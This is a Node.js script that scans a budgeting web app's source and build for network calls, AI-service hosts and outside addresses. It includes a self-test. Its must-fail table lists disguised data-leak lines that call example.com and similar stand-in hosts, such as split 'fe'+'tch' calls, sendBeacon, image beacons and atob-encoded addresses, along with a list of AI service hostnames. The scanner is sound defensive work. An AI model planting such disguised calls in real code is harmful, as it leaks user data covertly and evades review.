// check-no-ai: a static scan for anything that could send data off the phone or call an AI service.
// Run by hand, after `npm run build`:   npm run check:no-ai
// Check the rules themselves:           node scripts/check-no-ai.mjs --self-test
// The self-test runs every rule against a table of lines that must fail (known leaks and
// disguises) and a table that must pass (ordinary app code), and exits non-zero on any miss. Run
// it after any change to a rule.
//
// Its limit, stated plainly: a static scan cannot prove that no call exists. Code written to hide
// a call (built from pieces at run time, or reached through a name this scan does not know) can get
// past any list of patterns. This scan is one of three layers. The others are the content security
// policy in the built index.html, which the browser enforces on the page whatever the code looks
// like, and the runtime capture in e2e/network.spec.ts, which records every request a full session
// makes. docs/privacy-checks.md says what each layer proves and what it cannot.
//
// It fails when:
// 1. the source (src/, index.html, the stylesheet) uses a network API or anything that can reach an
//    address: fetch in any form, XMLHttpRequest, WebSocket, EventSource, sendBeacon, importScripts,
//    Image, an element made or given an address in code, an address attribute in JSX, a dynamic
//    import of anything but a relative path, computed access on a global object, a global object
//    held in a variable, atob, eval, a navigation away from the app, window.open,
//    RTCPeerConnection, WebTransport, a worker, an @import, a CSS url() to another address, or a
//    link that preconnects, prefetches or preloads another address. The one exception is the call
//    to the sync server in src/shared/api.ts. Comments are removed before these rules run, so a
//    comment that names one of them is not a failure;
// 2. the source or the build names an AI service;
// 3. the source or the build carries an address (http, https, ws, wss or protocol-relative) outside
//    a short allowlist of names that are never requested. The service worker and the workbox
//    runtime are scanned with the same rules as the app bundle.
// The app's own legitimate uses (its hash routes, its reload, its blob: download link) are allowed
// by pattern, and every allowed use is listed in the output so a reader can judge it.
import { existsSync, readdirSync, readFileSync, statSync } from 'node:fs';
import { extname, join, relative } from 'node:path';

const AI_HOST = /(openai\.com|anthropic\.com|claude\.ai|generativelanguage\.googleapis|aiplatform\.googleapis|cohere\.(ai|com)|mistral\.ai|huggingface\.co|replicate\.com|perplexity\.ai|groq\.com|together\.(ai|xyz)|api\.x\.ai|deepseek\.com|openrouter\.ai|ollama)/i;
// Absolute addresses, and protocol-relative ones (`//host.tld`, not preceded by a colon or a word character).
const ADDRESS = /(?:https?|wss?):\/\/[^\s"'`)<>\\]+|(?<![:\w/])\/\/[a-z0-9-]+(?:\.[a-z0-9-]+)*\.[a-z]{2,}[^\s"'`)<>\\]*/gi;
const ALLOWED_ADDRESSES = [
  // Namespace names, never requested: Preact compares an element's namespace with the SVG, MathML
  // and XHTML ones when it creates the element, and icon.svg declares the SVG one as its xmlns.
  { pattern: /^http:\/\/www\.w3\.org\/(2000\/svg|1998\/Math\/MathML|1999\/xhtml)$/, from: 'XML namespace name, in Preact and icon.svg' },
  // Workbox (workbox-precaching) names this page inside a console.warn string about precache
  // entries without revision info. A string in a warning, never requested.
  { pattern: /^https:\/\/bit\.ly\/wb-precache$/, from: 'documentation link in a workbox-precaching warning' },
];

// The app's one outside address: the sync server for shared expenses, which gets only ciphertext
// (src/shared/seal.ts). It is read from the app's own configuration, so no second one can slip in.
const SYNC_SERVER = /SYNC_SERVER: string = '(https:\/\/[a-z0-9.-]+)'/.exec(readFileSync('src/shared/config.ts', 'utf8'))?.[1];
if (!SYNC_SERVER) throw new Error('check-no-ai: src/shared/config.ts names no SYNC_SERVER');
ALLOWED_ADDRESSES.push({ pattern: new RegExp(`^${SYNC_SERVER.replace(/\./g, '\\.')}[;,]?$`), from: 'the sync server for shared expenses, src/shared/config.ts' });

const GLOBAL = '(?:window|globalThis|self)';
const SOURCE_RULES_NAVIGATION = /\blocation\s*=(?!=)|\blocation\.(href|assign|replace)\b|\bwindow\.open\b|\b(globalThis|self)\.open\b|(?<![.\w])open\s*\(/;

// Line rules for the source, tested on each line with comments removed. A rule's `allow` names the
// app's own uses of an otherwise forbidden form; a match it allows is listed, not failed.
const SOURCE_RULES = [
  {
    name: 'network API',
    test: /\b(fetch|XMLHttpRequest|WebSocket|EventSource|sendBeacon|importScripts)\b/,
    // src/shared/api.ts: the one call, to the sync server.
    allow: (line, _text, name) => (name === 'src/shared/api.ts' && /^\s*const response = await fetch\(SYNC_SERVER \+ path, \{\s*$/.test(line) ? 'the one network call, to the sync server' : null),
  },
  { name: 'image request', test: /\bImage\s*\(/ },
  { name: 'element created in code that loads an address', test: /createElement\(\s*['"`](img|script|iframe|link|object|embed|source|audio|video|frame|form)['"`]/i },
  {
    name: 'element address set in code',
    test: /\.(src|href|action|formAction|srcset|poster)\s*=(?!=)|setAttribute\(\s*['"`](src|href|action|formaction|data|srcset|poster)['"`]/i,
    // share.ts: the download link's href is a blob: address from URL.createObjectURL, given inline
    // or through a constant made from it in the same file.
    allow: (line, text) => {
      if (/\.href\s*=\s*URL\.createObjectURL\(/.test(line)) return 'blob: address from URL.createObjectURL (a download link)';
      const m = /\b\w+\.href\s*=\s*(\w+)\s*;/.exec(line);
      return m && new RegExp(`\\bconst ${m[1]} = URL\\.createObjectURL\\(`).test(text) ? 'blob: address from URL.createObjectURL (the download link)' : null;
    },
  },
  { name: 'dynamic import of a non-relative module', test: /\bimport\s*\(\s*(?!['"`]\.\.?\/)/ },
  // Also through a cast, as TypeScript needs it: `(window as any)['fe' + 'tch']`.
  { name: 'computed access on a global object', test: new RegExp(`\\b${GLOBAL}\\b\\s*(?:as\\s+[^)\\]\\n]+)?\\)?\\s*\\[|\\bReflect\\.(get|apply)\\b`) },
  // The first half of `const w: any = window; w['fe' + 'tch'](url)`.
  { name: 'global object held in a variable', test: new RegExp(`[=:(,]\\s*${GLOBAL}\\s*(?:as\\s+[^;\\n]+)?[;,)\\n]|[=:(,]\\s*${GLOBAL}\\s*$`) },
  // A property name assembled from pieces, read from a global object or from a value read from
  // one: `navigator['send' + 'Beacon']`, `window.navigator['se' + 'ndBeacon']`. An ordinary
  // computed key such as `{ [kind + 'Label']: v }` is not one.
  {
    name: 'property name assembled from pieces, on a global object',
    test: new RegExp(`\\b(?:${GLOBAL.slice(3, -1)}|navigator|document|location)\\b(?:\\s*\\.\\s*\\w+)*\\s*\\[[^\\]\\n]*\\+`),
  },
  { name: 'decoded text (atob)', test: /\batob\s*\(/ },
  { name: 'code from text (eval)', test: /\beval\s*\(|\bnew\s+Function\b|\bset(Timeout|Interval)\s*\(\s*['"`]/ },
  {
    name: 'navigation away from the app',
    test: SOURCE_RULES_NAVIGATION,
    // router.ts, useSheetRoute.ts: location.replace with a hash route from routeHref, which stays in
    // the page. useSheetRoute.ts: a bare `open(` that calls the file's own `const open = …`, not window.open.
    allow: (line, text) => {
      const others = line
        .replace(/\blocation\.replace\(\s*routeHref\(/g, '')
        .replace(/(?<![.\w])open\s*\(/g, (m) => (/\b(const|let|function)\s+open\b/.test(text) ? '' : m));
      if (SOURCE_RULES_NAVIGATION.test(others)) return null;
      return /\blocation\.replace\(\s*routeHref\(/.test(line) ? 'location.replace with a hash route (routeHref)' : "open( calls this file's own open function, not window.open";
    },
  },
  { name: 'peer or transport connection', test: /\bRTCPeerConnection\b|\bWebTransport\b|\bRTCDataChannel\b/ },
  // The app's one worker is registered by vite-plugin-pwa's client (virtual:pwa-register), not in src/.
  { name: 'worker', test: /\bnew\s+(Shared)?Worker\b|\bserviceWorker\.register\b/ },
  { name: 'stylesheet import', test: /@import\b/ },
  { name: 'CSS url() to another address', test: /url\(\s*['"]?\s*(?:[a-z]+:|\/\/)(?!data:)/i },
  { name: 'link that reaches out', test: /<link\b[^>]*\brel=["']?(preconnect|dns-prefetch)\b|<link\b[^>]*\brel=["']?(prefetch|preload|modulepreload)\b[^>]*\bhref=["']?(?:[a-z]+:|\/\/)/i },
];
// Allowed forms the app uses that no rule forbids, listed so the reader sees them.
const LISTED = [
  { test: /\blocation\.reload\s*\(\s*\)/, why: 'location.reload() reloads the same address' },
  { test: /\blocation\.hash\b/, why: 'location.hash reads or sets the hash route, which never leaves the page' },
];

// JSX attributes that make the browser load or send to an address. Checked in .tsx files over the
// whole text, so an attribute on its own line counts. `data` is checked on lowercase (DOM)
// elements only: on a component, such as `<Home data={data} />`, it is the app's own prop.
const JSX_ADDRESS_ATTRIBUTE = /(?<![\w-])(src|href|action|formAction|srcset|srcSet|poster|data)=(?!=)/g;
function jsxAllowed(attribute, rest) {
  if (attribute === 'href' && /^"#\/[\w/?=&-]*"/.test(rest)) return 'JSX href with a literal hash route';
  if (attribute === 'href' && /^\{routeHref\(/.test(rest)) return 'JSX href with a hash route (routeHref)';
  return null;
}

/**
 * The text with comments replaced by spaces, line breaks kept, so line numbers still match.
 * Strings and template text are kept as they are. A quote that a JS string cannot hold (an
 * apostrophe in JSX text) ends at the line's end, so it can never hide the rest of the file.
 */
function stripComments(text) {
  let out = '';
  let i = 0;
  let last = ''; // the last character of code, to tell a regular expression from a division
  while (i < text.length) {
    const ch = text[i];
    const next = text[i + 1];
    if (ch === '/' && next === '/') {
      while (i < text.length && text[i] !== '\n') { out += ' '; i += 1; }
    } else if (ch === '/' && next === '*') {
      const end = text.indexOf('*/', i + 2);
      const stop = end === -1 ? text.length : end + 2;
      out += text.slice(i, stop).replace(/[^\n]/g, ' ');
      i = stop;
    } else if (ch === '"' || ch === "'" || ch === '`') {
      let j = i + 1;
      while (j < text.length && text[j] !== ch && !(ch !== '`' && text[j] === '\n')) j += text[j] === '\\' ? 2 : 1;
      out += text.slice(i, j + 1);
      i = j + 1;
      last = ch;
    } else if (ch === '/' && /^$|[(,=:[!&|?{};+\-*%<>~^]$/.test(last)) {
      // A regular expression literal: copied whole, so its slashes and quotes are not read as code.
      let j = i + 1;
      let inClass = false;
      while (j < text.length && text[j] !== '\n' && (inClass || text[j] !== '/')) {
        if (text[j] === '\\') j += 1;
        else if (text[j] === '[') inClass = true;
        else if (text[j] === ']') inClass = false;
        j += 1;
      }
      out += text.slice(i, j + 1);
      i = j + 1;
      last = '/';
    } else {
      out += ch;
      if (!/\s/.test(ch)) last = ch;
      i += 1;
    }
  }
  return out;
}

/** Scans one text for AI services and addresses. Returns the problems and the allowlisted addresses met. */
function scanAddresses(name, text) {
  const problems = [];
  const met = [];
  if (AI_HOST.test(text)) problems.push(`${name}: names an AI service: ${text.match(AI_HOST)[0]}`);
  for (const address of text.match(ADDRESS) ?? []) {
    const allowed = ALLOWED_ADDRESSES.find((a) => a.pattern.test(address));
    if (allowed) met.push(`${address}  (${allowed.from})`);
    else problems.push(`${name}: foreign address ${address}`);
  }
  return { problems, met };
}

/**
 * Checks one source file. Addresses and AI services are looked for in the whole text, comments
 * included (a comment is no hiding place for an address); the line rules and the JSX rule run on
 * the text with comments removed.
 */
function checkSource(name, text) {
  const { problems, met } = scanAddresses(name, text);
  const allowed = [];
  const code = stripComments(text);
  const lines = code.split('\n');
  const original = text.split('\n');
  lines.forEach((line, i) => {
    const where = `${name}:${i + 1}`;
    const shown = (original[i] ?? '').trim();
    for (const rule of SOURCE_RULES) {
      if (!rule.test.test(line)) continue;
      const why = rule.allow?.(line, code, name);
      if (why) allowed.push(`${where} ${why}: ${shown}`);
      else problems.push(`${where} ${rule.name}: ${shown}`);
    }
    for (const listed of LISTED) if (listed.test.test(line)) allowed.push(`${where} ${listed.why}: ${shown}`);
  });
  if (name.endsWith('.tsx')) {
    for (const m of code.matchAll(JSX_ADDRESS_ATTRIBUTE)) {
      const tag = [...code.slice(0, m.index).matchAll(/<([A-Za-z][\w.-]*)/g)].pop()?.[1] ?? '';
      if (m[1] === 'data' && !/^[a-z]/.test(tag)) continue;
      const lineNo = code.slice(0, m.index).split('\n').length;
      const where = `${name}:${lineNo}`;
      const shown = (original[lineNo - 1] ?? '').trim();
      const why = jsxAllowed(m[1], code.slice(m.index + m[0].length));
      if (why) allowed.push(`${where} ${why}: ${shown}`);
      else problems.push(`${where} JSX address attribute ${m[1]} on <${tag}>: ${shown}`);
    }
  }
  return { problems, allowed, met };
}

// The self-test: every MUST_FAIL entry must give at least one problem, and every MUST_PASS entry
// none. Each entry is [file name, text]; the name sets which rules apply (.tsx adds the JSX rule).
const MUST_FAIL = [
  ['plant.ts', "void fetch('./log/1250');"],
  ['src/shared/api.ts', 'void fetch(url);'],
  ['plant.ts', '  const response = await fetch(SYNC_SERVER + path, {'],
  ['plant.ts', `const url = '${SYNC_SERVER}.evil.test';`],
  ['plant.ts', 'const f = globalThis.fetch; void f(url);'],
  ['plant.ts', "(window as any)['fe' + 'tch'](url);"],
  ['plant.ts', "const w: any = window; w['fe' + 'tch'](url);"],
  ['plant.ts', "navigator['send' + 'Beacon'](url, data);"],
  ['plant.ts', "window.navigator['se' + 'ndBeacon'](url, data);"],
  ['plant.ts', "const target = atob('aHR0cHM6Ly9leGFtcGxlLmNvbS9w');"],
  ['plant.ts', "const target = '//example.com/p.gif?d=' + data;"],
  ['plant.ts', "new Image().src = './p/' + data + '.gif';"],
  ['plant.ts', "new Image().src = 'https://example.com/p.gif';"],
  ['plant.ts', "void import('https://example.com/m.js');"],
  ['plant.ts', 'const m = await import(name);'],
  ['plant.ts', "location.href = 'https://example.com/?d=' + data;"],
  ['plant.ts', 'location.assign(next);'],
  ['plant.ts', 'location.replace(next);'],
  ['plant.ts', 'location = next;'],
  ['plant.ts', "window.open('./log/' + data);"],
  ['plant.ts', "const open = (q) => q; window.open('./log/' + data);"],
  ['plant.ts', "const open = (q) => q; open('./x'); location.assign(url);"],
  ['plant.ts', "open('./log/' + data);"],
  ['plant.ts', "new Worker('./w.js');"],
  ['plant.ts', "new SharedWorker('./w.js');"],
  ['plant.ts', 'const pc = new RTCPeerConnection();'],
  ['plant.ts', 'const t = new WebTransport(url);'],
  ['plant.ts', 'eval(code);'],
  ['plant.ts', 'const run = new Function(code);'],
  ['plant.ts', 'const x = new XMLHttpRequest();'],
  ['plant.ts', 'const s = new WebSocket(url);'],
  ['plant.ts', 'const e = new EventSource(url);'],
  ['plant.ts', 'navigator.sendBeacon(url, data);'],
  ['plant.ts', "const s = document.createElement('script');"],
  ['plant.ts', "const f = document.createElement('form'); f.action = './log/' + data; f.submit();"],
  ['plant.ts', "img.setAttribute('src', url);"],
  ['plant.ts', "const host = 'api.openai.com';"],
  ['plant.ts', "const url = 'https://collector.example.net/c';"],
  ['plant.ts', "const url = 'wss://example.com/s';"],
  ['styles.css', '@import url(https://example.com/x.css);'],
  ['styles.css', '.x { background: url(//example.com/x.png); }'],
  ['index.html', '<link rel="preconnect" href="https://example.com">'],
  ['index.html', '<link rel="dns-prefetch" href="//example.com">'],
  ['index.html', '<link rel="prefetch" href="https://example.com/x">'],
  ['Home.tsx', "<img src={'./p/' + summary.spentCents + '.gif'} alt=\"\" />"],
  ['Home.tsx', "<img src={atob('aHR0cHM6Ly9leGFtcGxlLmNvbS9w') + summary.spentCents} alt=\"\" />"],
  ['Home.tsx', "<form action={'./log/' + amount} method=\"post\"><button>Go</button></form>"],
  ['Home.tsx', "<a href={'./log/' + amount}>x</a>"],
  ['Home.tsx', '<object data={url} />'],
  ['Home.tsx', '<img\n  alt=""\n  srcSet={url}\n/>'],
  ['Home.tsx', '<button formAction={url}>Send</button>'],
  ['Home.tsx', "<video poster={'./p/' + amount + '.png'} />"],
  ['Home.tsx', "<p>Don't miss this.</p>\n<img src={'./p/' + amount + '.gif'} />"],
];
const MUST_PASS = [
  ['src/shared/api.ts', '  const response = await fetch(SYNC_SERVER + path, {'],
  ['ok.ts', `const server = '${SYNC_SERVER}';`],
  ['ok.ts', '// we never fetch anything here, and (window) is not touched'],
  ['ok.ts', '/* fetch( and window[ in a block comment */ const a = 1;'],
  ['ok.ts', "const request = indexedDB.open('budget-app', 3);"],
  ['ok.ts', 'draft.data = x;'],
  ['ok.ts', "const labels = { [kind + 'Label']: v };"],
  ['ok.ts', "const pick = rows[index + 1];"],
  ['ok.ts', 'a.href = URL.createObjectURL(blob);'],
  ['ok.ts', 'const url = URL.createObjectURL(file);\nlink.href = url;'],
  ['ok.ts', 'else location.replace(routeHref(parent));'],
  ['ok.ts', "const open = (query) => query;\nopen({ sheet: 'add' });"],
  ['ok.ts', 'window.location.reload();'],
  ['ok.ts', "const kind = event.data === 'restored' ? 'restored' : 'changed';"],
  ['ok.ts', "channel.postMessage('changed');"],
  ['ok.ts', 'const prefetchCount = 1;'],
  ['ok.ts', "const path = hash.replace(/^#\\/?/, '').split(/[/?]/)[0] ?? '';"],
  ['ok.ts', "const half = total / 2; const quote = \"it's fine\";"],
  ['ok.tsx', '<a href="#/history">See all</a>'],
  ['ok.tsx', '<a class="card" href="#/savings" onClick={openWithBack(\'savings\')}>'],
  ['ok.tsx', '<a\n  class="tab"\n  href={routeHref(t.route)}\n>'],
  ['ok.tsx', '<Home data={data} today={today} />'],
  ['ok.tsx', '<span class="key" data-testid="backup-line" />'],
  // An apostrophe in JSX text must not hide what follows it. (A rule word in visible text, such as
  // "fetch", does fail: without a parser the scan cannot tell JSX text from code.)
  ['ok.tsx', "<p>This phone's budget stays here.</p>\n<a href=\"#/backup\">Back up</a>"],
  ['ok.css', '.x { background: var(--card); }'],
];

function selfTest() {
  const misses = [];
  for (const [name, text] of MUST_FAIL) {
    if (checkSource(name, text).problems.length === 0) misses.push(`should fail, passed: [${name}] ${text}`);
  }
  for (const [name, text] of MUST_PASS) {
    const { problems } = checkSource(name, text);
    if (problems.length) misses.push(`should pass, failed: [${name}] ${text}\n    ${problems.join('\n    ')}`);
  }
  console.log(`check-no-ai self-test: ${MUST_FAIL.length} lines that must fail, ${MUST_PASS.length} that must pass`);
  if (misses.length) {
    console.error(`check-no-ai self-test: FAILED, ${misses.length} miss${misses.length === 1 ? '' : 'es'}:\n  ${misses.join('\n  ')}`);
    process.exit(1);
  }
  console.log('check-no-ai self-test: every rule behaved');
}

function main() {
  const walk = (dir) => readdirSync(dir).flatMap((name) => {
    const path = join(dir, name);
    return statSync(path).isDirectory() ? walk(path) : [path];
  });
  const show = (path) => relative('.', path).replace(/\\/g, '/');
  if (!existsSync('dist')) {
    console.error('check-no-ai: no dist/ folder. Run npm run build first.');
    process.exit(1);
  }
  const problems = [];
  const allowedUses = [];
  const metAddresses = new Map();
  const remember = (met, file) => { for (const a of met) metAddresses.set(a, [...(metAddresses.get(a) ?? []), file]); };

  // 1. The source: everything under src/, the notification code the service worker imports, plus index.html (the stylesheet is src/ui/styles.css).
  const sourceFiles = [...walk('src'), ...walk('public').filter((f) => f.endsWith('.js')), 'index.html'];
  for (const file of sourceFiles) {
    const result = checkSource(show(file), readFileSync(file, 'utf8'));
    problems.push(...result.problems);
    allowedUses.push(...result.allowed);
    remember(result.met, show(file));
  }

  // 2. The build: every text file, the service worker and the workbox runtime among them.
  const BINARY = new Set(['.png', '.ico', '.jpg', '.jpeg', '.gif', '.webp', '.woff', '.woff2']);
  const builtFiles = walk('dist');
  const textFiles = builtFiles.filter((f) => !BINARY.has(extname(f).toLowerCase()));
  for (const file of textFiles) {
    const result = scanAddresses(show(file), readFileSync(file, 'utf8'));
    problems.push(...result.problems);
    remember(result.met, show(file));
  }

  console.log('check-no-ai: a static scan cannot prove that no call exists; it is one layer of three, with the content security policy and the runtime capture (docs/privacy-checks.md).');
  console.log(`check-no-ai: scanned ${sourceFiles.length} source files (src/, public/*.js and index.html) for ${SOURCE_RULES.length} kinds of network reach, JSX address attributes, AI services and addresses`);
  console.log(`check-no-ai: scanned ${textFiles.length} text files of ${builtFiles.length} built files in dist/ for AI services and addresses (${builtFiles.length - textFiles.length} binary files skipped):`);
  for (const f of textFiles) console.log(`  ${show(f)}`);
  console.log(`check-no-ai: ${allowedUses.length} allowed use${allowedUses.length === 1 ? '' : 's'} in the source:`);
  for (const use of allowedUses) console.log(`  ${use}`);
  console.log(`check-no-ai: ${metAddresses.size} allowlisted address${metAddresses.size === 1 ? '' : 'es'} met:`);
  for (const [key, files] of metAddresses) console.log(`  ${key} in ${[...new Set(files)].join(', ')}`);

  if (problems.length) {
    console.error(`check-no-ai: FAILED, ${problems.length} problem${problems.length === 1 ? '' : 's'}:`);
    console.error(problems.map((p) => `  ${p}`).join('\n'));
    process.exit(1);
  }
  console.log('check-no-ai: clean');
}

if (process.argv.includes('--self-test')) selfTest();
else main();
